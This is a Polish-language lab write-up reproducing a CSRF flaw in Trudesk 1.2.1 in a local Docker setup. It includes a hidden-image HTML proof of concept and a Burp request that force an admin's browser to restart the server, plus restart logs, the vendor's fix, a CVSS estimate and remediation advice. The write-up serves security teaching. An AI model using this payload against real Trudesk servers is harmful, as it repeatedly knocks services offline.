# Zadanie 6.3 — CSRF → restart serwera (Trudesk < 1.2.2, CWE-352, DoS)

> **Cel:** wykorzystać CSRF na `GET /api/v1/admin/restart` w Trudesk — zmusić
> przeglądarkę zalogowanego admina do wysłania żądania restartującego serwer
> (atak DoS: każde wejście na złośliwą stronę = kolejny restart).

| | |
|---|---|
| **Aplikacja** | Trudesk 1.2.1 (`docker-compose-cwe-352-ex1.yml`) → `http://127.0.0.1:8118` |
| **Komponenty** | trudesk + MongoDB + Elasticsearch |
| **Endpoint** | `GET /api/v1/admin/restart` (akcja zmieniająca stan przez GET, bez tokenu CSRF) |
| **Skutek** | restart serwera → DoS (CWE-352) |

## a) Uruchomienie
```bash
cd ~/Desktop/cyberbezpieczenstwo/lab9_2026-12-07
sudo docker compose -f docker-compose-cwe-352-ex1.yml up -d
sudo docker compose -f docker-compose-cwe-352-ex1.yml ps
```
> Cięższy stack (Elasticsearch) — start ~1–2 min. W compose jest `restart: always`,
> co po ataku podnosi serwer z powrotem — dobrze obrazuje „pętlę DoS".

## b) Konto admina
Rejestracja pierwszego konta (`admin` / `123`) → konto administracyjne (endpoint
`/api/v1/admin/restart` wymaga uprawnień admina).

## c) Złośliwe żądanie
Dwa warianty dowodu:

**HTML (PoC do hostowania)** — [`exploit.html`](exploit.html):
```html
<img src="http://127.0.0.1:8118/api/v1/admin/restart" style="display:none;">
```
Zalogowany admin otwiera stronę → przeglądarka pobiera „obrazek" = wysyła
`GET /api/v1/admin/restart` z cookie sesji.

**Burp Repeater (użyty tutaj):** wziąłem uwierzytelnione żądanie z HTTP history
(`GET /api/v1/settings`) → Send to Repeater → zmieniłem ścieżkę na:
```
GET /api/v1/admin/restart HTTP/1.1
Host: 127.0.0.1:8118
Cookie: <sesja admina>          # brak jakiegokolwiek tokenu CSRF
```

## d) Atak — serwer się restartuje
Po `Send` (lub otwarciu `exploit.html`) w logach serwera:
```
2026-12-07T12:01:17: PM2 log: App [trudesk:0] exited with code [0] via signal [SIGINT]
2026-12-07T12:01:17: PM2 log: pid=35 msg=process killed
2026-12-07T12:01:17: PM2 log: App [trudesk:0] starting in -fork mode-
2026-12-07T12:01:17: PM2 log: App [trudesk:0] online
... (powtórnie o 12:02:10 po kolejnym Send)
```
Każde żądanie ubija i restartuje proces Trudesk → **powtarzalny DoS**.

Podgląd logów:
```bash
sudo docker logs -f cwe-352-ex1-truedesk
```

![Logi PM2 – restart Trudesk po ataku CSRF](screeny/01_restart_logi.png)

## e) Jak naprawiono (Trudesk ≥ 1.2.2)
Dodano ochronę CSRF i zmieniono wrażliwą akcję tak, by nie dało się jej
wywołać prostym cross-site GET: wymagany token/weryfikacja pochodzenia żądania
oraz metoda inna niż GET dla akcji zmieniającej stan.

## f) Ocena krytyczności (CVSS 3.1 — propozycja)
Niewymagający uwierzytelnienia atakującego CSRF, ale konieczne jest, by ofiara
(admin) otworzyła stronę (UI:R); skutek = pełna niedostępność usługi (A:H):
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H  => 6.5 (Medium)
```
(do weryfikacji na kalkulatorze NVD). Biznesowo istotne — powtarzalny DoS na
systemie helpdesk.

## Na czym polega błąd (CWE-352)
Akcja administracyjna zmieniająca stan (restart) jest dostępna przez **GET** i
chroniona wyłącznie cookie sesji, bez tokenu CSRF ani weryfikacji `Origin`.
Przeglądarka dołącza cookie automatycznie, więc obca strona może wyzwolić akcję.

## Jak naprawić
- Akcje zmieniające stan tylko przez **POST/PUT/DELETE**, nigdy GET.
- **Token CSRF** weryfikowany po stronie serwera + sprawdzanie `Origin`/`Referer`.
- `SameSite` na cookie sesji; wrażliwe akcje admina za dodatkowym potwierdzeniem.
